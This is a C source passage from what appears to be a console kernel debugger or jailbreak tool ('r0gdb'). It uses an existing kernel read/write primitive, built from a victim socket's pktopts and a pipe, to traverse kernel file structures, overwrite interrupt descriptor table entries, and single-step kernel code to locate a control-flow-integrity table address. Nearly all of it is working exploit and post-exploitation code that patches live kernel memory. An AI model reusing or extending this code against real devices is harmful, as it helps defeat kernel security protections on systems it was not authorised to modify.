            uint64_t reg_before = prev_frame[i];  // should hold either the sy_call addr or the cfi table end (a kernel ptr either way)
            uint64_t reg_after = regs[i];         // should hold the offset relative to the table start/end (at most the size of this cfi table)
            if (reg_before < 0xFFFF800000000000ULL || reg_before > 0xFFFFFFFFFFFFF000ULL || reg_after > 0x8000ULL)
                continue;

            if (reg_after == 0)
                continue; // i figured its safer to restart and try a different syscall, which is then guaranteed to be non 0

            // sanity check, some other reg + reg_after should hold reg_before
            int found_right_reg = 0;
            for (int j = 5; j <= 20; j++) 
            {
                if (j == i) continue;
                if (regs[j] + reg_after == reg_before) 
                {
                    found_right_reg = 1;
                    break;
                }
            }
            if (!found_right_reg)
                continue;

            if (reg_before == syscall_cfi_table_traced_sy_call) 
            {
                syscall_cfi_table_base_or_end = syscall_cfi_table_traced_sy_call - reg_after;
                syscall_cfi_table_is_end = 0;
                regs[2] &= ~0x100;  // stop tracing
                return;
            }
            if (reg_after + syscall_cfi_table_traced_sy_call == reg_before) 
            {
                syscall_cfi_table_base_or_end = syscall_cfi_table_traced_sy_call + reg_after;
                syscall_cfi_table_is_end = 1;
                regs[2] &= ~0x100;  // stop tracing
                return;
            }
        }
    }

    memcpy(prev_frame, regs, sizeof(prev_frame));
}

uint64_t r0gdb_find_syscall_cfi_table_jmp_int3_addr(void) 
{
    if (offsets.syscall_before == kdata_base)
        return 0;

    if(r0gdb_instrument(0))
        return 0;

    int(*p_getppid)() = WRAPPER(getppid);
    trace_find_syscall_cfi_table_base_or_end_start_checks = 0;
    kmemcpy(&syscall_cfi_table_traced_sy_call, (void*)(offsets.sysents + 48*SYS_getppid + 8), 8);
    trace_prog = trace_find_syscall_cfi_table_base_or_end;
    if(set_trace())
    {
        trace_prog = 0;
        return 0;
    }
    p_getppid();
    trace_prog = 0;

    if (syscall_cfi_table_base_or_end == 0)
    {
        int(*p_getpid)() = WRAPPER(getpid);
        trace_find_syscall_cfi_table_base_or_end_start_checks = 0;
        kmemcpy(&syscall_cfi_table_traced_sy_call, (void*)(offsets.sysents + 48*SYS_getpid + 8), 8);
        trace_prog = trace_find_syscall_cfi_table_base_or_end;
        if(set_trace())
        {
            trace_prog = 0;
            return 0;
        }
        p_getpid();
        trace_prog = 0;
    }

    if (syscall_cfi_table_base_or_end == 0)
        return 0;

    // some fws have a `mov     rax, gs:0` as the first instruction
    // set user gsbase, its not used anyway
    if (set_user_gsbase(kstack - 0x2000))
        return 0;
        
    // make int3 use r0gdb's int1 stuff
    char og_idt3[16];    
    copyout(og_idt3, offsets.idt+16*3, sizeof(og_idt3));

    uint64_t int1_handler;
    copyout(&int1_handler, offsets.idt+16*1, 2);
    copyout((char*)&int1_handler + 2, offsets.idt+16*1+6, 6);
    uint8_t int1_ist_index;
    copyout(&int1_ist_index, offsets.idt+16*1+4, 1);
    
    kmemcpy((char*)(offsets.idt+16*3), (char*)&int1_handler, 2);
    kmemcpy((char*)(offsets.idt+16*3+6), (char*)&int1_handler+2, 6);
    kmemcpy((char*)(offsets.idt+16*3+4), &int1_ist_index, 1);
	
    struct regs regs;
    struct regs regs_before;

    uint64_t syscall_cfi_table_jmp_int3_addr = 0;

    // single step first 700 entries to try and find the jmp to int3
    for (int i = 0; i < 700; i++)
    {
        uint64_t entry_rip = syscall_cfi_table_is_end ? (syscall_cfi_table_base_or_end - i * 8) : (syscall_cfi_table_base_or_end + i * 8);
        
        // execute jmp of cfi table entry
        memset(&regs, 0, sizeof(regs));
        regs.rip = entry_rip;
        regs.rsp = kstack;
        regs.eflags = 0x102;
        run_in_kernel(&regs);

        if ((regs.rip % 16) != 0 || (regs.rip > entry_rip && regs.rip < entry_rip + 15))
        {
            // what we have just executed was not a jmp, syscall_cfi_table_base is wrong, bail
            break;
        }

        // set arg regs to something valid, in case first instruction is a memory read
        regs.rdi = kstack - 0x2000;
        regs.rsi = kstack - 0x2000;
        regs.rdx = kstack - 0x2000;
        regs.rcx = kstack - 0x2000;
        regs.r8  = kstack - 0x2000;
        regs.r9  = kstack - 0x2000;
        regs.rbp = kstack - 0x2000;
        regs.eflags = 0x102;
        memcpy(&regs_before, &regs, sizeof(regs));

        // run first instruction
        run_in_kernel(&regs);

        // assume if no register changed, except for rip increasing by 1, then we hit an int3
        // there are other instructions that fit this criteria, like nop and hlt, but they realistically wont be here
        if (regs.rip == regs_before.rip + 1 &&
            memcmp(&regs, &regs_before, __builtin_offsetof(struct regs, rip)) == 0 &&
            memcmp((char*)(&regs) + __builtin_offsetof(struct regs, rip) + 8, 
                   (char*)(&regs_before) + __builtin_offsetof(struct regs, rip) + 8, 
                   sizeof(regs) - __builtin_offsetof(struct regs, rip) - 8) == 0)
        {
            // found it
            syscall_cfi_table_jmp_int3_addr = entry_rip;
            break;
        }
    }

    // restore int3
    kmemcpy((char*)(offsets.idt+16*3), og_idt3, sizeof(og_idt3));
    
    return syscall_cfi_table_jmp_int3_addr;
}

int set_offsets(void);

static int r0gdb_init_with_offsets(void)
{
    if(init_pipe())
        return -1;
    if(!victim_pktopts)
    {
        uint64_t fd;
        if(copyout(&fd, proc+0x48, sizeof(fd)) != sizeof(fd) || !fd)
            return -1;
        uint64_t ofiles;
        if(copyout(&ofiles, fd, sizeof(ofiles)) != sizeof(ofiles) || !ofiles)
            return -1;
        uint64_t victim_file;
        if(copyout(&victim_file, ofiles+8+victim_fd*48,
                   sizeof(victim_file)) != sizeof(victim_file) || !victim_file)
            return -1;
        uint64_t victim_sock;
        if(copyout(&victim_sock, victim_file,
                   sizeof(victim_sock)) != sizeof(victim_sock) || !victim_sock)
            return -1;
        uint64_t so_pcb;
        if(copyout(&so_pcb, victim_sock+24, sizeof(so_pcb)) != sizeof(so_pcb)
        || !so_pcb
        || copyout(&victim_pktopts, so_pcb+288,
                   sizeof(victim_pktopts)) != sizeof(victim_pktopts)
        || !victim_pktopts)
            return -1;
    }
    return 0;
}

int r0gdb_init(void* ds, int a, int b, uintptr_t c, uintptr_t d)
{
    master_fd = a;
    victim_fd = b;
    victim_pktopts = 0;
    if(c && c < (UINT64_C(1) << 48))
    {
        const struct r0gdb_bootstrap* bootstrap = (const void*)c;
        if(bootstrap->magic == R0GDB_BOOTSTRAP_MAGIC && bootstrap->kpipe_addr)
        {
            the_pipe[0] = bootstrap->rwpipe[0];
            the_pipe[1] = bootstrap->rwpipe[1];
            rpipe = bootstrap->kpipe_addr;
            inherited_pipe = 1;
        }
    }
    else
    {
        victim_pktopts = c;
    }
    kdata_base = d;
    /*
     * TODO(FW_PORT): verify what anchor the new elfldr passes and what anchor
     * was used to produce its prosper0gdb offsets.  Add an explicit firmware
     * correction here only when those two verified addresses differ.
     *
     * The 2.50 elfldr ABI reports the SDK data anchor, while the 2.50
     * prosper0gdb table was produced relative to the kernel image's older
     * kdata anchor.  They differ by 0x1010000.  Firmware 3.00+ uses the same
     * anchor on both sides.
     */
    uint32_t ver = r0gdb_get_fw_version();
    if(!ver)
        return -1;
    if((ver >> 16) <= 0x270)
        kdata_base -= 0x1010000;
    if(!set_offsets())
    {
        return r0gdb_init_with_offsets();
    }
    return -1;
}

//kernel_get_fw_version from sb's sdk
uint32_t r0gdb_get_fw_version(void)
{
    static uint32_t cached = 0;
    if(cached)
        return cached;
    int mib[2] = {1, 46};
    unsigned int version = 0;
    size_t size = sizeof(version);
    if(sysctl(mib, 2, &version, &size, 0, 0) != 0 || size < sizeof(version) || version == 0)
        return 0;
    cached = version;
    return version;
}
